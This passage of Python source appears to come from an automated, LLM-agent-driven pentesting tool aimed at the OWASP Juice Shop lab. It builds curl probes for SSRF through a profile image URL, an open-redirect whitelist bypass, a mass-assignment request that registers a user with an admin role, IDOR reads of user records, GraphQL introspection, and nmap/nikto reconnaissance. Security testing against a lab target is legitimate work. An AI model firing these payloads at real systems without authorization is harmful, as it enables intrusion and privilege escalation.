        puerto = puerto or 80
        # Sin sesión estas dos devuelven 401 en Juice Shop: la
        # confirmación real va en la cadena autenticada (cadena.py).
        # Se mantienen como sonda de superficie/diferencial y porque
        # el ejecutor valida que imageUrl solo apunte al loopback.
        return [
            # Fase 10.4: multipart (la ruta lee imageUrl vía multer;
            # con JSON/urlencoded no llega, corridas 13 y 14).
            _curl(f"{base}/profile/image/url", "-X", "POST",
                  "-F",
                  f"imageUrl=http://localhost:{puerto}/robots.txt"),
            _curl(f"{base}/profile/image/url", "-X", "POST",
                  "-F",
                  f"imageUrl=http://localhost:{puerto}"
                  "/optimus-inexistente-7f3a.txt"),
            # Fase 10: bypass de lista blanca por subcadena hacia el
            # marcador .invalid (curl no sigue la redirección).
            _curl(f"{base}/redirect?to=https://optimus.invalid/"
                  "optimus-lab?pwned=https://github.com/juice-shop/"
                  "juice-shop"),
            _curl(f"{base}/redirect?to=https://optimus.invalid/"
                  "optimus-lab%23https://github.com/juice-shop/"
                  "juice-shop"),
            _curl(f"{base}/file-upload"),
        ]


ESPECIALISTAS_OWASP: dict[str, EspecialistaOWASP] = {
    clase.clave: clase() for clase in (
        Inyeccion, XSS, AutenticacionJWT, ControlAccesoIDOR,
        ExposicionDatos, SSRFSubida)
}


def acciones_recon_base(host: str,
                        puerto: int | None) -> list[list[str]]:
    """Acciones base de recon ampliadas (Fase 6)."""
    base = _base_url(host, puerto)
    nmap = ["nmap", "-sT", "-sV", "-Pn", "-n",
            "--script", "http-title,http-headers,banner",
            "--max-rate", "200"]
    if puerto:
        nmap += ["-p", str(puerto)]
    return [
        nmap + [host],
        ["whatweb", "-a", "3", "--no-errors", f"{base}/"],
        ["nikto", "-h", base, "-maxtime", "90s", "-timeout", "10",
         "-nointeractive"],
        _curl(f"{base}/", "-I"),
    ] + ([["testssl.sh", "--quiet", "--protocols", "--headers",
           f"{host}:{puerto}"]] if puerto == 443 else [])


# -- especialistas API REST/GraphQL (Fase 6.1) ------------------------------
#
# Aplicaciones web y APIs se prueban ahora; móvil (APK/IPA) y
# escritorio/AD quedan como fases futuras documentadas (ver
# docs/fase-6-1-arsenal-y-distribuidor.md).

import json as _json

_METODOS_API = ("get", "post", "put", "patch", "delete", "head", "options")
_RE_RUTA_API = re.compile(r"^/[A-Za-z0-9._~%/{}/-]{0,160}$")


def parsear_openapi(documento) -> list[dict]:
    """Endpoints de un OpenAPI del blanco (solo rutas y métodos).

    Acepta dict o texto JSON. Descarta rutas con ``..``, URLs absolutas
    y métodos fuera de la lista; acota a 100 endpoints. No sigue
    referencias externas: el descubrimiento ocurre en alcance.
    """
    if isinstance(documento, str):
        try:
            documento = _json.loads(documento)
        except _json.JSONDecodeError as exc:
            raise ValueError(f"OpenAPI no es JSON válido: {exc}") from exc
    if not isinstance(documento, dict):
        raise ValueError("OpenAPI debe ser un objeto JSON")
    rutas = documento.get("paths")
    if not isinstance(rutas, dict):
        return []
    endpoints: list[dict] = []
    for ruta in sorted(rutas):
        if not isinstance(ruta, str) or not _RE_RUTA_API.match(ruta) \
                or ".." in ruta or "://" in ruta:
            continue
        operaciones = rutas[ruta]
        if not isinstance(operaciones, dict):
            continue
        metodos = [m.upper() for m in _METODOS_API if m in operaciones]
        if metodos:
            endpoints.append({"ruta": ruta, "metodos": metodos})
        if len(endpoints) >= 100:
            break
    return endpoints


def acciones_desde_openapi(host: str, puerto: int | None,
                           endpoints: list[dict],
                           maximo: int = 20) -> list[list[str]]:
    """Curl de lectura por endpoint descubierto (ids de laboratorio)."""
    base = _base_url(host, puerto)
    acciones: list[list[str]] = []
    for endpoint in endpoints[:maximo]:
        ruta = re.sub(r"\{[^}]+\}", "1", endpoint["ruta"])
        if "GET" in endpoint["metodos"]:
            acciones.append(_curl(f"{base}{ruta}"))
        if "OPTIONS" in endpoint["metodos"]:
            acciones.append(_curl(f"{base}{ruta}", "-X", "OPTIONS"))
    return acciones[:maximo]


class ApiREST(EspecialistaOWASP):
    clave = "api-rest"
    nombre = "API REST (BOLA, mass assignment, ritmo)"
    cwe = "CWE-862"
    prompt = (
        "Especialista API REST: descubre OpenAPI en alcance, métodos, "
        "autenticación, BOLA/IDOR por id, mass assignment y límite de "
        "ritmo con el ritmo del contrato. Solo lectura salvo registro "
        "de laboratorio.")

    def acciones_base(self, host, puerto, ritmo: int = 5):
        base = _base_url(host, puerto)
        acciones = [
            _curl(f"{base}/openapi.json"),
            _curl(f"{base}/swagger.json"),
            _curl(f"{base}/api-docs"),
            _curl(f"{base}/api/Users", "-X", "OPTIONS"),
            _curl(f"{base}/api/Users/1"),
            _curl(f"{base}/api/Users/2"),
            _curl(f"{base}/api/Users", "-X", "POST",
                  "-H", "Content-Type: application/json",
                  "-d", '{"email":"optimus-api@example.invalid",'
                        '"password":"OptimusLab123!","role":"admin"}'),
        ]
        # Ritmo: tantas sondas como permite el contrato (máx. 5),
        # diferenciadas para no deduplicarlas.
        for i in range(max(1, min(ritmo, 5))):
            acciones.append(_curl(
                f"{base}/rest/user/whoami",
                "-H", f"X-Optimus-Probe: {i + 1}"))
        return acciones


class ApiGraphQL(EspecialistaOWASP):
    clave = "api-graphql"
    nombre = "API GraphQL"
    cwe = "CWE-200"
    prompt = (
        "Especialista GraphQL: introspección, __typename, errores que "
        "filtran esquema y autorización por campo. Sin consultas de "
        "volcado masivo.")

    def acciones_base(self, host, puerto):
        base = _base_url(host, puerto)
        return [
            _curl(f"{base}/graphql", "-X", "POST",
                  "-H", "Content-Type: application/json",
                  "-d", '{"query":"{__schema{queryType{name} '
                        'types{name}}}"}'),
            _curl(f"{base}/graphql?query=%7B__typename%7D"),
            _curl(f"{base}/graphql", "-X", "POST",
                  "-H", "Content-Type: application/json",
                  "-d", '{"query":"{__type(name:\\"User\\")'
                        '{fields{name}}}"}'),
        ]


ESPECIALISTAS_API: dict[str, EspecialistaOWASP] = {
    clase.clave: clase() for clase in (ApiREST, ApiGraphQL)
}
